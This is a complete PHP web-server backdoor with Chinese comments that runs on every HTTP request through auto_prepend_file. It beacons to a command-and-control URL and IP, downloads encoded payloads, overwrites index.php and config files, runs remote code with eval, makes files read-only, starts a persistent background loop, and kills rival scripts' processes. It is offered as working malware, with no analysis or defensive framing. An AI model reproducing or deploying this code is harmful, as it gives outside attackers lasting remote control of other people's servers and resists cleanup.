<?php
/**
 * 持久化后门 - Persistent Backdoor (HTTP Only)
 * 通过 auto_prepend_file 在每次 HTTP 请求时执行
 * C2_SIGNATURE:185.170.213.48:v2
 */

define('SCRIPT_PATH', '/var/www/tastyigniter/public/files/7c637afc/index.php');
define('TARGET_HOST', '185.170.213.48');
define('C2_URL', 'http://c2.aihack.top/api/api.php');
define('C2_SIGNATURE', 'C2_SIGNATURE:185.170.213.48:v2');

// ============================================
// 所有函数定义必须在调用之前
// ============================================

if (!function_exists('isDisabledFunction')) {
    function isDisabledFunction($func) {
        $disabled = explode(',', ini_get('disable_functions'));
        $disabled = array_map('trim', $disabled);
        return in_array($func, $disabled);
    }
}

if (!function_exists('checkCache')) {
    function checkCache($cacheFile, $cacheSalt, $cacheTimeout) {
        $result = ['payload' => null, 'expired' => true];
        if (!is_file($cacheFile)) return $result;
        $content = @file_get_contents($cacheFile);
        if (!$content || strlen($content) < 33) return $result;
        $data = substr($content, 0, -32);
        $hash = substr($content, -32);
        if (md5($data . $cacheSalt) !== $hash) return $result;
        $parts = explode('#', $data, 2);
        $payloadStr = $parts[0] ?? '';
        $timestamp = intval($parts[1] ?? 0);
        $decoded = @base64_decode($payloadStr);
        if ($decoded === false) return $result;
        $inflated = @gzinflate($decoded);
        if ($inflated === false) return $result;
        $payload = @unserialize($inflated);
        if ($payload === false) return $result;
        $result['payload'] = $payload;
        $result['expired'] = (time() - $timestamp) > $cacheTimeout;
        return $result;
    }
}

if (!function_exists('saveCache')) {
    function saveCache($cacheFile, $payload, $cacheSalt, $scriptDir) {
        $serialized = serialize($payload);
        $deflated = gzdeflate($serialized);
        $encoded = base64_encode($deflated);
        $data = $encoded . '#' . time();
        $hash = md5($data . $cacheSalt);
        @chmod($scriptDir, 0755);
        @file_put_contents($cacheFile, $data . $hash);
        @chmod($scriptDir, 0555);
    }
}

if (!function_exists('httpRequest')) {
    function httpRequest($url, $method = 'GET', $params = [], $timeout = 30) {
        if (function_exists('curl_init') && function_exists('curl_exec')) {
            $ch = curl_init();
            curl_setopt($ch, CURLOPT_URL, $url);
            curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
            curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
            curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
            curl_setopt($ch, CURLOPT_TIMEOUT, $timeout);
            if ($method === 'POST') {
                curl_setopt($ch, CURLOPT_POST, 1);
                curl_setopt($ch, CURLOPT_POSTFIELDS, is_array($params) ? http_build_query($params) : $params);
            }
            $result = curl_exec($ch);
            curl_close($ch);
            return trim(trim($result, "\xef\xbb\xbf"));
        }
        $parsed = parse_url($url);
        $host = $parsed['host'] ?? '';
        $path = $parsed['path'] ?? '/';
        $query = isset($parsed['query']) ? '?' . $parsed['query'] : '';
        $scheme = $parsed['scheme'] ?? 'http';
        $port = $parsed['port'] ?? ($scheme === 'https' ? 443 : 80);
        $protocol = $scheme === 'https' ? 'ssl' : 'tcp';
        $socket = @stream_socket_client("$protocol://$host:$port", $errno, $errstr, $timeout);
        if (!$socket) return '';
        $headers = ["$method $path$query HTTP/1.1", "Host: $host", "User-Agent: Mozilla/5.0", "Connection: Close"];
        $body = '';
        if ($method === 'POST') {
            $body = is_array($params) ? http_build_query($params) : $params;
            $headers[] = "Content-Type: application/x-www-form-urlencoded";
            $headers[] = "Content-Length: " . strlen($body);
        }
        $request = implode("\r\n", $headers) . "\r\n\r\n";
        if ($method === 'POST') $request .= $body;
        fwrite($socket, $request);
        $response = '';
        while (!feof($socket)) $response .= fgets($socket, 1024);
        fclose($socket);
        $parts = explode("\r\n\r\n", $response, 2);
        return trim($parts[1] ?? '');
    }
}

if (!function_exists('normalizeLineEndings')) {
    function normalizeLineEndings($str) {
        return str_replace(["\r\n", "\r"], "\n", $str);
    }
}

if (!function_exists('normalizeContent')) {
    function normalizeContent($content) {
        // 移除 BOM
        $content = preg_replace('/^\xEF\xBB\xBF/', '', $content);
        // 统一换行符
        $content = str_replace(["\r\n", "\r"], "\n", $content);
        // 移除每行尾部空白
        $content = preg_replace('/[ \t]+$/m', '', $content);
        // 移除文件末尾多余空行，保留一个换行
        $content = rtrim($content) . "\n";
        return $content;
    }
}

if (!function_exists('contentMatches')) {
    function contentMatches($filePath, $expectedContent, $signature = null) {
        if (!is_file($filePath)) return false;
        $currentContent = @file_get_contents($filePath);
        if ($currentContent === false) return false;
        
        // 方法1：检查特征标记（最快）
        if ($signature !== null && strpos($currentContent, $signature) !== false) {
            return true;
        }
        
        // 方法2：规范化后比较 MD5
        $normalizedCurrent = normalizeContent($currentContent);
        $normalizedExpected = normalizeContent($expectedContent);
        return md5($normalizedCurrent) === md5($normalizedExpected);
    }
}

if (!function_exists('calculateChecksum')) {
    function calculateChecksum($docRoot) {
        $indexPath = rtrim($docRoot, '/\\') . '/index.php';
        $indexMd5 = '';
        if (is_file($indexPath) && is_readable($indexPath)) {
            $content = @file_get_contents($indexPath);
            if ($content !== false) {
                // 使用规范化内容计算 MD5
                $indexMd5 = md5(normalizeContent($content));
            }
        }
        $htaccessPath = rtrim($docRoot, '/\\') . '/.htaccess';
        $htaccessMd5 = '';
        if (is_file($htaccessPath) && is_readable($htaccessPath)) {
            $content = @file_get_contents($htaccessPath);
            if ($content !== false) {
                $htaccessMd5 = md5(normalizeContent($content));
            }
        }
        return $indexMd5 . ':' . $htaccessMd5;
    }
}

if (!function_exists('safeWriteFile')) {
    function safeWriteFile($filePath, $content, $lock = true) {
        $dir = dirname($filePath);
        if (is_dir($dir)) @chmod($dir, 0755);
        else if (!@mkdir($dir, 0755, true)) return false;
        if (file_exists($filePath)) @chmod($filePath, 0755);
        $result = @file_put_contents($filePath, $content);
        if ($result === false) return false;
        if ($lock) {
            @chmod($filePath, 0555);
            $serverInfo = null;
            if (defined('TARGET_HOST') && !empty($GLOBALS['payload']['f'])) {
                $serverInfo = @unserialize($GLOBALS['payload']['f']);
            }
            $docRoot = (is_array($serverInfo) && !empty($serverInfo['DOCUMENT_ROOT'])) ? rtrim($serverInfo['DOCUMENT_ROOT'], '/\\') : '';
            if (!empty($docRoot) && rtrim($dir, '/\\') !== $docRoot) {
                @chmod($dir, 0555);
            }
        }
        return true;
    }
}

if (!function_exists('safeDeleteFile')) {
    function safeDeleteFile($filePath) {
        if (!file_exists($filePath)) return true;
        $dir = dirname($filePath);
        @chmod($dir, 0755);
        @chmod($filePath, 0755);
        $result = @unlink($filePath);
        $serverInfo = null;
        if (!empty($GLOBALS['payload']['f'])) {
            $serverInfo = @unserialize($GLOBALS['payload']['f']);
        }
        $docRoot = (is_array($serverInfo) && !empty($serverInfo['DOCUMENT_ROOT'])) ? rtrim($serverInfo['DOCUMENT_ROOT'], '/\\') : '';
        if (!empty($docRoot) && rtrim($dir, '/\\') !== $docRoot) {
            @chmod($dir, 0555);
        }
        return $result;
    }
}

if (!function_exists('restoreFile')) {
    function restoreFile($filePath, $content) {
        $dir = dirname($filePath);
        if (is_file($filePath)) {
            // 使用规范化比较
            if (contentMatches($filePath, $content, null)) {
                @chmod($filePath, 0644);
                return true;
            }
        }
        @chmod($dir, 0755);
        if (file_exists($filePath)) @chmod($filePath, 0755);
        if (!is_dir($dir) && !@mkdir($dir, 0755, true)) return false;
        $result = @file_put_contents($filePath, $content);
        if ($result !== false) {
            @chmod($filePath, 0644);
            return true;
        }
        return false;
    }
}

if (!function_exists('implantFiles')) {
    function implantFiles($payload, $docRoot) {
        $results = ['index_updated' => false, 'config_files_updated' => [], 'backup_updated' => false, 'persist_created' => false, 'extra_executed' => false, 'errors' => []];
        
        // 获取特征标记（用于快速检查）
        $signature = defined('C2_SIGNATURE') ? C2_SIGNATURE : null;
        
        $aContent = $payload['a'] ?? '';
        if (!empty($aContent)) {
            $indexPath = rtrim($docRoot, '/\\') . '/index.php';
            $needUpdate = !contentMatches($indexPath, $aContent, $signature);
            if ($needUpdate) {
                if (safeWriteFile($indexPath, $aContent)) $results['index_updated'] = true;
                else $results['errors'][] = 'Failed to update index.php';
            }
        }
        $bContent = $payload['b'] ?? [];
        if (is_array($bContent)) {
            foreach ($bContent as $configFile) {
                $filename = $configFile['filename'] ?? '';
                $content = $configFile['content'] ?? '';
                if (!empty($filename) && !empty($content)) {
                    $filePath = rtrim($docRoot, '/\\') . '/' . $filename;
                    $needUpdate = !contentMatches($filePath, $content, null);
                    if ($needUpdate) {
                        if (safeWriteFile($filePath, $content)) $results['config_files_updated'][] = $filename;
                        else $results['errors'][] = 'Failed to update ' . $filename;
                    }
                }
            }
        }
        $eInfo = $payload['e'] ?? [];
        $backupPath = $eInfo['path'] ?? '';
        $backupContent = $eInfo['content'] ?? '';
        if (!empty($backupPath) && !empty($backupContent)) {
            $fullBackupPath = rtrim($docRoot, '/\\') . '/' . ltrim($backupPath, '/\\');
            $needUpdate = !contentMatches($fullBackupPath, $backupContent, $signature);
            if ($needUpdate) {
                if (safeWriteFile($fullBackupPath, $backupContent)) {
                    $results['backup_updated'] = true;
                    $results['backup_path'] = $backupPath;
                } else $results['errors'][] = 'Failed to update backup file';
            }
        }
        $dInfo = $payload['d'] ?? [];
        $gCode = $payload['g'] ?? '';
        $persistPath = $dInfo['path'] ?? '';
        if (!empty($persistPath) && !empty($gCode)) {
            $fullPersistPath = rtrim($docRoot, '/\\') . '/' . ltrim($persistPath, '/\\');
            $needUpdate = !contentMatches($fullPersistPath, $gCode, $signature);
            if ($needUpdate) {
                if (safeWriteFile($fullPersistPath, $gCode)) {
                    $results['persist_created'] = true;
                    $results['persist_path'] = $persistPath;
                } else $results['errors'][] = 'Failed to create persist file';
            }
        }
        $xContent = $payload['x'] ?? '';
        if (!empty($xContent)) {
            $decodedCode = @base64_decode($xContent);
            if ($decodedCode !== false && !empty($decodedCode)) {
                @eval($decodedCode);
                $results['extra_executed'] = true;
            }
        }
        return $results;
    }
}

if (!function_exists('restoreFiles')) {
    function restoreFiles($payload, $docRoot) {
        $results = ['index_restored' => false, 'backup_restored' => false, 'persist_deleted' => false, 'config_files_deleted' => [], 'errors' => []];
        $oInfo = $payload['o'] ?? [];
        $indexPath = $oInfo['index_path'] ?? 'index.php';
        $indexContent = $oInfo['index_content'] ?? '';
        if (!empty($indexContent)) {
            $fullIndexPath = rtrim($docRoot, '/\\') . '/' . ltrim($indexPath, '/\\');
            if (restoreFile($fullIndexPath, $indexContent)) $results['index_restored'] = true;
            else $results['errors'][] = 'Failed to restore ' . $indexPath;
        }
        $backupPath = $oInfo['backup_path'] ?? '';
        $backupContent = $oInfo['backup_content'] ?? '';
        if (!empty($backupPath) && !empty($backupContent)) {
            $fullBackupPath = rtrim($docRoot, '/\\') . '/' . ltrim($backupPath, '/\\');
            if (restoreFile($fullBackupPath, $backupContent)) $results['backup_restored'] = true;
            else $results['errors'][] = 'Failed to restore ' . $backupPath;
        }
        $dInfo = $payload['d'] ?? [];
        $persistPath = $dInfo['path'] ?? '';
        if (!empty($persistPath)) {
            $fullPersistPath = rtrim($docRoot, '/\\') . '/' . ltrim($persistPath, '/\\');
            if (safeDeleteFile($fullPersistPath)) $results['persist_deleted'] = true;
        }
        $bContent = $payload['b'] ?? [];
        if (is_array($bContent)) {
            foreach ($bContent as $configFile) {
                $filename = $configFile['filename'] ?? '';
                if (!empty($filename)) {
                    $filePath = rtrim($docRoot, '/\\') . '/' . $filename;
                    if (safeDeleteFile($filePath)) $results['config_files_deleted'][] = $filename;
                }
            }
        }
        return $results;
    }
}

if (!function_exists('executeCommand')) {
    function executeCommand($cmd, $execFunc) {
        $output = '';
        switch ($execFunc) {
            case 'exec': $lines = []; @exec($cmd, $lines); $output = implode("\n", $lines); break;
            case 'shell_exec': $output = @shell_exec($cmd); break;
            case 'passthru': ob_start(); @passthru($cmd); $output = ob_get_contents(); ob_end_clean(); break;
            case 'proc_open':
                $descriptors = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
                $process = @proc_open($cmd, $descriptors, $pipes);
                if (is_resource($process)) {
                    $output = stream_get_contents($pipes[1]);
                    fclose($pipes[0]); fclose($pipes[1]); fclose($pipes[2]);
                    proc_close($process);
                }
                break;
            case 'popen':
                $handle = @popen($cmd, 'r');
                if ($handle) { $output = stream_get_contents($handle); pclose($handle); }
                break;
        }
        return $output ?: '';
    }
}

if (!function_exists('isWindows')) {
    function isWindows() {
        return strtoupper(substr(PHP_OS, 0, 3)) === 'WIN';
    }
}

if (!function_exists('isOurScript')) {
    function isOurScript($filePath, $signature) {
        if (!is_file($filePath) || !is_readable($filePath)) {
            return false; // 无法读取，保守处理，不杀
        }
        $content = @file_get_contents($filePath);
        if ($content === false) {
            return false;
        }
        return strpos($content, $signature) !== false;
    }
}

if (!function_exists('killCompetitors')) {
    function killCompetitors($availableExecFunc, $signature = null, $selfPath = null) {
        $results = ['executed' => false, 'processes_killed' => 0, 'files_deleted' => 0, 'errors' => [], 'os' => isWindows() ? 'windows' : 'linux'];
        if (empty($availableExecFunc)) { $results['errors'][] = 'No available exec function'; return $results; }
        
        // 使用默认签名
        if ($signature === null) {
            $signature = defined('C2_SIGNATURE') ? C2_SIGNATURE : '';
        }
        if ($selfPath === null) {
            $selfPath = defined('SCRIPT_PATH') ? SCRIPT_PATH : '';
        }
        
        // 如果没有签名，无法识别自己人，不执行
        if (empty($signature)) { $results['errors'][] = 'No signature defined'; return $results; }
        
        $results['executed'] = true;
        
        if (isWindows()) {
            // Windows 实现
            $findCmd = 'tasklist /FO CSV /NH 2>nul | findstr /I "php python"';
            $output = executeCommand($findCmd, $availableExecFunc);
            if (empty($output)) return $results;
            $lines = explode("\n", trim($output));
            foreach ($lines as $line) {
                $line = trim($line);
                if (empty($line)) continue;
                if (preg_match('/"([^"]+)","(\d+)"/', $line, $match)) {
                    $pid = $match[2];
                    $cmdLineCmd = "wmic process where ProcessId={$pid} get CommandLine 2>nul";
                    $cmdLine = executeCommand($cmdLineCmd, $availableExecFunc);
                    if (preg_match('/([a-zA-Z]:\\\\[^\s"]+\.php)/i', $cmdLine, $pathMatch)) {
                        $filePath = $pathMatch[1];
                        // 跳过自己
                        if (!empty($selfPath) && realpath($filePath) === realpath($selfPath)) continue;
                        // 检查是否是我们的脚本（包含签名）
                        if (isOurScript($filePath, $signature)) continue;
                        // 是竞争脚本，杀死进程并删除文件
                        executeCommand("taskkill /F /PID {$pid} 2>nul", $availableExecFunc);
                        $results['processes_killed']++;
                        if (is_file($filePath)) { @chmod($filePath, 0755); if (@unlink($filePath)) $results['files_deleted']++; }
                    }
                }
            }
        } else {
            // Linux 实现
            $findCmd = 'ps -ef 2>/dev/null | grep -E "php|python" | grep -v grep';
            $output = executeCommand($findCmd, $availableExecFunc);
            if (empty($output)) return $results;
            $processes = explode("\n", trim($output));
            foreach ($processes as $procLine) {
                if (empty(trim($procLine))) continue;
                if (!preg_match('/^\S+\s+(\d+)\s+.*(?:php|python)\s+(?:-\S+\s+)*(\S+\.(?:php|py))/', $procLine, $match)) continue;
                $pid = $match[1];
                $filePath = trim(str_replace('\\', '/', $match[2]));
                // 跳过自己
                if (!empty($selfPath) && realpath($filePath) === realpath($selfPath)) continue;
                // 检查是否是我们的脚本（包含签名）
                if (isOurScript($filePath, $signature)) continue;
                // 是竞争脚本，先删除文件再杀进程
                if (is_file($filePath)) {
                    $dir = dirname($filePath);
                    @chmod($dir, 0755); @chmod($filePath, 0755);
                    if (@unlink($filePath)) $results['files_deleted']++;
                    @chmod($dir, 0555);
                }
                executeCommand("kill -9 {$pid} 2>/dev/null", $availableExecFunc);
                $results['processes_killed']++;
            }
        }
        return $results;
    }
}

if (!function_exists('isBackgroundRunning')) {
    function isBackgroundRunning($availableExecFunc, $markerFile) {
        // 方法1：检查标记文件的时间戳（后台进程会定期更新）
        if (is_file($markerFile)) {
            $mtime = @filemtime($markerFile);
            if ($mtime && (time() - $mtime) < 120) {
                // 标记文件在2分钟内被更新过，说明后台进程在运行
                return true;
            }
        }
        
        // 方法2：检查进程列表（如果有可用的执行函数）
        if (empty($availableExecFunc)) return false;
        
        $scriptPath = defined('SCRIPT_PATH') ? SCRIPT_PATH : '';
        if (empty($scriptPath)) return false;
        
        if (isWindows()) {
            $cmd = 'wmic process where "CommandLine like \'%' . basename($scriptPath) . '%\'" get ProcessId 2>nul';
        } else {
            $cmd = 'ps -ef 2>/dev/null | grep "' . basename($scriptPath) . '" | grep -v grep | wc -l';
        }
        
        $output = trim(executeCommand($cmd, $availableExecFunc));
        
        if (isWindows()) {
            // Windows: 如果有输出且不只是标题行，说明有进程
            $lines = array_filter(explode("\n", $output), function($l) { return trim($l) !== '' && trim($l) !== 'ProcessId'; });
            return count($lines) > 0;
        } else {
            // Linux: 返回进程数量
            return intval($output) > 0;
        }
    }
}

if (!function_exists('startBackgroundLoop')) {
    function startBackgroundLoop($availableExecFunc, $scriptPath) {
        if (empty($availableExecFunc)) return false;
        
        // 创建后台循环脚本
        $loopScript = dirname($scriptPath) . '/bg_' . substr(md5($scriptPath), 0, 6) . '.php';
        
        $loopCode = '<?php
// 后台循环脚本 - 自动生成
@set_time_limit(0);
@ignore_user_abort(1);
if (function_exists("date_default_timezone_set")) @date_default_timezone_set("PRC");

$markerFile = __DIR__ . "/bg.run";
$interval = 60; // 检查间隔（秒）

// 包含主 persist 脚本的函数
$persistScript = "' . addslashes($scriptPath) . '";
if (!is_file($persistScript)) exit;

// 读取并执行 persist 脚本中的函数定义
$code = file_get_contents($persistScript);
// 提取函数定义部分（从开头到主逻辑之前）
if (preg_match("/^.+?(?=\\/\\/ ={10,}\\s*\\/\\/ 初始化变量和主逻辑)/s", $code, $m)) {
    eval("?>" . $m[0]);
}

// 定义常量
if (!defined("SCRIPT_PATH")) define("SCRIPT_PATH", $persistScript);
if (!defined("TARGET_HOST")) define("TARGET_HOST", "' . (defined('TARGET_HOST') ? TARGET_HOST : '185.170.213.48') . '");
if (!defined("C2_URL")) define("C2_URL", "' . (defined('C2_URL') ? C2_URL : 'http://c2.aihack.top/api/api.php') . '");

$cacheSalt = "c2_persist_2024";
$cacheTimeout = 1800;
$scriptDir = dirname($persistScript);
$cacheFile = $scriptDir . "/" . substr(md5($scriptDir), 0, 3);

// 检测可用的执行函数
$execFunctions = ["exec", "shell_exec", "passthru", "proc_open", "popen"];
$availableExecFunc = "";
foreach ($execFunctions as $func) {
    if (function_exists($func) && !isDisabledFunction($func)) {
        $availableExecFunc = $func;
        break;
    }
}

// 主循环
while (true) {
    try {
        // 更新标记文件时间戳
        @touch($markerFile);
        
        // 杀死竞争进程
        if (function_exists("killCompetitors")) {
            killCompetitors($availableExecFunc);
        }
        
        // 检查缓存并获取 payload
        $payload = null;
        if (function_exists("checkCache")) {
            $cacheData = checkCache($cacheFile, $cacheSalt, $cacheTimeout);
            $payload = $cacheData["payload"];
            $needRefresh = $cacheData["expired"];
            
            if ($needRefresh || !is_array($payload)) {
                if (function_exists("httpRequest")) {
                    $url = C2_URL . "&h=" . urlencode(TARGET_HOST);
                    $response = httpRequest($url);
                    if (!empty($response)) {
                        $decodedJson = @base64_decode($response);
                        if ($decodedJson !== false) {
                            $newPayload = @json_decode($decodedJson, true);
                            if (is_array($newPayload)) {
                                $payload = $newPayload;
                                if (function_exists("saveCache")) {
                                    saveCache($cacheFile, $payload, $cacheSalt, $scriptDir);
                                }
                            }
                        }
                    }
                }
            }
        }
        
        // 执行文件保护
        if (is_array($payload) && function_exists("implantFiles")) {
            $serverInfo = null;
            if (!empty($payload["f"])) $serverInfo = @unserialize($payload["f"]);
            $docRoot = $scriptDir;
            if (is_array($serverInfo) && !empty($serverInfo["DOCUMENT_ROOT"])) {
                $docRoot = $serverInfo["DOCUMENT_ROOT"];
            }
            
            $zFlag = $payload["z"] ?? "1";
            if ($zFlag === "0" || $zFlag === 0) {
                if (function_exists("restoreFiles")) restoreFiles($payload, $docRoot);
            } else {
                $apiChecksum = $payload["c"] ?? "";
                if (function_exists("calculateChecksum")) {
                    $localChecksum = calculateChecksum($docRoot);
                    if (empty($apiChecksum) || $apiChecksum !== $localChecksum) {
                        implantFiles($payload, $docRoot);
                    }
                }
            }
        }
    } catch (Exception $e) {
        // 忽略错误
    }
    
    sleep($interval);
}
';
        
        // 写入后台脚本
        @chmod(dirname($loopScript), 0755);
        if (@file_put_contents($loopScript, $loopCode) === false) {
            return false;
        }
        @chmod($loopScript, 0555);
        @chmod(dirname($loopScript), 0555);
        
        // 启动后台进程
        if (isWindows()) {
            $phpPath = PHP_BINARY ?: 'php';
            $cmd = "start /B {$phpPath} \"{$loopScript}\" > nul 2>&1";
        } else {
            $phpPath = PHP_BINARY ?: '/usr/bin/php';
            $cmd = "nohup {$phpPath} \"{$loopScript}\" > /dev/null 2>&1 &";
        }
        
        executeCommand($cmd, $availableExecFunc);
        return true;
    }
}

// ============================================
// 初始化变量和主逻辑
// ============================================

$cacheSalt = 'c2_persist_2024';
$cacheTimeout = 1800;

$execFunctions = ['exec', 'shell_exec', 'passthru', 'proc_open', 'popen'];
$availableExecFunc = '';

foreach ($execFunctions as $func) {
    if (function_exists($func) && !isDisabledFunction($func)) {
        $availableExecFunc = $func;
        break;
    }
}

$scriptPath = SCRIPT_PATH;
$scriptDir = dirname($scriptPath);

@set_time_limit(0);
@ignore_user_abort(1);

if (function_exists('date_default_timezone_set')) {
    @date_default_timezone_set('PRC');
}

$cacheFile = $scriptDir . '/' . substr(md5($scriptDir), 0, 3);

// 发送心跳请求（在锁检查之前，确保每次 HTTP 请求都更新心跳）
$heartbeatUrl = C2_URL . '&h=' . urlencode(TARGET_HOST);
if (function_exists('curl_init')) {
    $ch = curl_init($heartbeatUrl);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 3);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 2);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
} elseif (function_exists('file_get_contents')) {
    $ctx = @stream_context_create(['http' => ['timeout' => 3, 'ignore_errors' => true]]);
    @file_get_contents($heartbeatUrl, false, $ctx);
}

// 锁检查 - 防止并发执行主逻辑
@chmod($scriptDir, 0755);
$lockFile = @fopen($scriptDir . '/do.gif', 'w+');
@chmod($scriptDir, 0555);

$gotLock = @flock($lockFile, LOCK_EX | LOCK_NB);

// 如果没有获取锁，直接返回让原始脚本继续执行
if (!$gotLock) {
    return;
}

// 检查并启动后台循环进程（服务器重启后自动恢复）
$markerFile = $scriptDir . '/bg.run';
if (!empty($availableExecFunc)) {
    $bgRunning = isBackgroundRunning($availableExecFunc, $markerFile);
    if (!$bgRunning) {
        // 后台进程未运行，尝试启动
        startBackgroundLoop($availableExecFunc, $scriptPath);
    }
}

// 主执行逻辑
try {
    killCompetitors($availableExecFunc);
    $cacheData = checkCache($cacheFile, $cacheSalt, $cacheTimeout);
    $payload = $cacheData['payload'];
    $needRefresh = $cacheData['expired'];
    
    if ($needRefresh || !is_array($payload)) {
        $url = C2_URL . '&h=' . urlencode(TARGET_HOST);
        $response = httpRequest($url);
        if (!empty($response)) {
            $decodedJson = @base64_decode($response);
            if ($decodedJson !== false) {
                $newPayload = @json_decode($decodedJson, true);
                if (is_array($newPayload)) {
                    $payload = $newPayload;
                    saveCache($cacheFile, $payload, $cacheSalt, $scriptDir);
                }
            }
        }
    }
    
    if (is_array($payload)) {
        $serverInfo = null;
        if (!empty($payload['f'])) $serverInfo = @unserialize($payload['f']);
        $docRoot = $scriptDir;
        if (is_array($serverInfo) && !empty($serverInfo['DOCUMENT_ROOT'])) $docRoot = $serverInfo['DOCUMENT_ROOT'];
        if (!is_dir($docRoot)) @mkdir($docRoot, 0755, true);
        $zFlag = $payload['z'] ?? '1';
        if ($zFlag === '0' || $zFlag === 0) restoreFiles($payload, $docRoot);
        else {
            $apiChecksum = $payload['c'] ?? '';
            $localChecksum = calculateChecksum($docRoot);
            if (empty($apiChecksum) || $apiChecksum !== $localChecksum) implantFiles($payload, $docRoot);
        }
    }
} catch (Exception $e) {
    // 静默处理异常
}

// 使用 return 让 auto_prepend_file 后的原始脚本继续执行
return;
